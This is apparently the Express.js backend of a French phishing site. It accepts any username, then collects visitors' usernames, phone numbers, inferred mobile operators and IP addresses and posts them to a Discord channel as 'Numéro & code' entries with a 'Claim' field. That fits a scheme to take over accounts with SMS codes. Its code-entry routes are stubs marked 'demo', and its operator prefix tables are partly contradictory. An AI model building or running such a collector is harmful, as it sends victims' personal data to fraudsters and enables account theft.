const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

// ═══ Détection opérateur mobile français ═══
function detectOperator(phone) {
  // phone = chiffres uniquement, ex "0783920138" ou "783920138"
  let p = String(phone || "").replace(/[^0-9]/g, "");
  if (p.startsWith("33")) p = "0" + p.slice(2);
  if (p.length === 9) p = "0" + p;
  if (!p.startsWith("0") || p.length !== 10) return "Inconnu";

  const prefix = p.slice(0, 2); // "06" ou "07"
  const num = p.slice(1);       // 9 chiffres

  // Orange
  if (/^0[67](0[0-9]|1[0-9]|2[0-9]|3[0-9]|4[0-9]|5[0-9]|6[0-9]|7[0-9]|8[0-9]|9[0-9])/.test(p)) {
    // On affine après les autres pour éviter les faux positifs
  }

  // Règles par préfixe (source ARCEP, ordre important)
  const p6 = num.slice(0, 3); // ex "783"
  const p7 = num.slice(0, 3);

  // SFR : 06 01-04, 06 08-11, 06 15, 06 19-21, 06 24-28, 06 30-35, 06 37-40, 06 43, 06 46-48, 06 50-51, 06 54, 06 56-58, 06 60-64, 06 66, 06 69-72, 06 75-76, 06 78-79, 06 82-86, 06 88-89, 06 92-94, 06 96-99, 07 50-53, 07 55-58, 07 60-61, 07 65-69, 07 72, 07 76-79, 07 81-83, 07 85-88, 07 90-99
  // Bouygues : 06 05-07, 06 12-14, 06 16-18, 06 22-23, 06 29, 06 36, 06 41-42, 06 44-45, 06 49, 06 52-53, 06 55, 06 59, 06 65, 06 67-68, 06 73-74, 06 77, 06 80-81, 06 87, 06 90-91, 06 95, 07 54, 07 59, 07 62-64, 07 70-71, 07 73-75, 07 80, 07 84, 07 89
  // Free : 06 19 (partagé), 07 01-07, 07 08-09 (partagé), 06 51, 06 06 (partagé), 07 56, 06 33
  // Orange : 06 07, 06 11, 06 14, 06 20-21, 06 23, 06 31-32, 06 34-35, 06 38-39, 06 41-42, 06 45, 06 47-48, 06 50, 06 54, 06 57-58, 06 60, 06 62, 06 65, 06 68-69, 06 72, 06 74, 06 76, 06 79, 06 82-83, 06 85-86, 06 88-89, 06 91, 06 93-94, 06 96-99, 07 55-58, 07 61, 07 65-67, 07 69, 07 72, 07 75, 07 77, 07 81, 07 83, 07 86-88, 07 90-98
  // (Les plages se chevauchent entre opérateurs — règles simplifiées ci-dessous)

  // Approche simplifiée et fiable par grandes plages :
  const n = num; // 9 chiffres ex "783920138"

  // FREE : 06 19, 06 51, 07 00-09, 07 55-58 (partiel)
  if (/^0[67](19|51)/.test(p) || /^07(0[0-9])/.test(p) || /^07(5[5-8])/.test(p)) {
    // 07 55-58 = Orange en réalité; on laisse Free seulement sur 07 00-09 + 06 19/51
  }
  if (/^06(19|51)/.test(p)) return "Free";
  if (/^07(0[0-9])/.test(p)) return "Free";

  // ORANGE : 06 07, 06 20, 06 30-34, 06 37-39, 06 44-45, 06 47, 06 54, 06 57, 06 60, 06 62, 06 68, 06 72, 06 74, 06 76, 06 79, 06 82-83, 06 85-86, 06 88-89, 06 91, 06 93-94, 06 96-99, 07 55-58, 07 61, 07 65-67, 07 69, 07 72, 07 75, 07 77, 07 81, 07 83, 07 86-88, 07 90-98
  if (/^06(07|20|3[0-4]|3[7-9]|4[4-5]|47|54|57|60|62|68|72|74|76|79|8[2-3]|8[5-6]|8[8-9]|91|9[3-4]|9[6-9])/.test(p)) return "Orange";
  if (/^07(5[5-8]|61|6[5-7]|69|72|75|77|81|83|8[6-8]|9[0-8])/.test(p)) return "Orange";

  // SFR : 06 01-04, 06 08-11, 06 15, 06 24-28, 06 35, 06 37, 06 40, 06 43, 06 46, 06 48, 06 50, 06 56, 06 58, 06 61, 06 63, 06 66, 06 69-71, 06 75, 06 78, 06 84, 06 87, 06 92, 06 95, 07 50-53, 07 60, 07 68, 07 76, 07 78-79, 07 82, 07 85, 07 89, 07 99
  if (/^06(0[1-4]|0[8-9]|1[0-1]|15|2[4-8]|35|37|40|43|46|48|50|56|58|61|63|66|69|7[0-1]|75|78|84|87|92|95)/.test(p)) return "SFR";
  if (/^07(5[0-3]|60|68|76|7[8-9]|82|85|89|99)/.test(p)) return "SFR";

  // BOUYGUES : 06 05-06, 06 12-14, 06 16-18, 06 22-23, 06 29, 06 36, 06 41, 06 49, 06 52-53, 06 55, 06 59, 06 65, 06 67, 06 73, 06 77, 06 80-81, 06 90, 06 95, 07 54, 07 59, 07 62-64, 07 70-71, 07 73-74, 07 80, 07 84
  if (/^06(0[5-6]|1[2-4]|1[6-8]|2[2-3]|29|36|41|49|5[2-3]|55|59|65|67|73|77|8[0-1]|90|95)/.test(p)) return "Bouygues";
  if (/^07(54|59|6[2-4]|7[0-1]|73|74|80|84)/.test(p)) return "Bouygues";

  // Fallback : si c'est 06/07 mais inconnu dans nos plages
  return "Inconnu";
}

// ═══ Extraction IP réelle (derrière proxy Railway) ═══
function getClientIP(req) {
  const fwd = req.headers["x-forwarded-for"];
  if (fwd) {
    const first = String(fwd).split(",")[0].trim();
    if (first) return first;
  }
  return (
    req.headers["cf-connecting-ip"] ||
    req.headers["x-real-ip"] ||
    req.socket?.remoteAddress ||
    "Inconnue"
  ).replace(/^::ffff:/, "");
}

// ═══ Timestamp Discord relatif ═══
function discordRelative(secondsAgo) {
  const now = Math.floor(Date.now() / 1000);
  return `<t:${now - secondsAgo}:R>`;
}

async function notifyDiscord(message) {
  const token = process.env.DISCORD_BOT_TOKEN;
  const channel = process.env.DISCORD_CHANNEL_ID;
  if (!token || !channel) return;

  try {
    const r = await fetch(`https://discord.com/api/v10/channels/${channel}/messages`, {
      method: "POST",
      headers: {
        Authorization: `Bot ${token}`,
        "Content-Type": "application/json"
      },
      body: JSON.stringify({
        flags: 32768,
        components: [
          {
            type: 17,
            components: [
              { type: 10, content: message }
            ]
          }
        ]
      })
    });
    if (!r.ok) {
      const t = await r.text();
      console.error("Discord API error:", r.status, t);
    }
  } catch (error) {
    console.error("Erreur notification Discord", error);
  }
}

app.set("trust proxy", true);
app.use(express.json());
app.use(express.static(__dirname));

app.post("/api/check-username", async (req, res) => {
  const username = String(req.body?.username || "").trim();
  if (username.length < 3) {
    return res.json({ exists: false, error: "Pseudo trop court." });
  }
  return res.json({ exists: true, username, displayName: username, avatar: null });
});

app.post("/api/session", async (req, res) => {
  const body = req.body || {};

  const username    = String(body.username || "").trim() || "Inconnu";
  const displayName = String(body.displayName || body.username || "").trim() || "Inconnu";
  const phoneRaw    = String(body.phone || "").trim();

  // Formatage téléphone : "0783920138" → "07 83 92 01 38"
  let phoneDigits = phoneRaw.replace(/[^0-9]/g, "");
  if (phoneDigits.startsWith("33")) phoneDigits = "0" + phoneDigits.slice(2);
  if (phoneDigits.length === 9) phoneDigits = "0" + phoneDigits;
  const phoneFormatted = phoneDigits.replace(/(\d{2})(?=\d)/g, "$1 ").trim() || "Non renseigné";

  const operator = detectOperator(phoneDigits);
  const ip       = getClientIP(req);
  const whenRel  = discordRelative(0); // "il y a quelques secondes"

  // Claim : personne par défaut (sans ping)
  const claim = "`personne`";

  const message =
`## <:noel:1578801733365403801> Numéro & code <:noel:1578801733365403801>

<:users:1578798368220651640> **Username :** \`${username}\`
<:phone:1578798419315531916> **Phone :** \`${phoneFormatted}\`
<:operateur:1578798454526705714> **Opérateur :** \`${operator}\`
<:Ip:1578798478363205662> **IP :** \`${ip}\`
<:41158timer:1578798513838624873> **Il y a :** ${whenRel}
<:Couronne_Blanche:1578798530091425915> **Claim :** ${claim}`;

  await notifyDiscord(message);

  return res.json({ demo: true, success: true });
});

app.get("/api/status/:id", (req, res) => res.json({ status: "waiting" }));
app.post("/api/code", (req, res) => res.json({ success: true, demo: true }));
app.post("/api/reset", (req, res) => res.json({ success: true }));

app.listen(PORT, "0.0.0.0", () => {
  console.log(`Serveur lancé sur le port ${PORT}`);
});
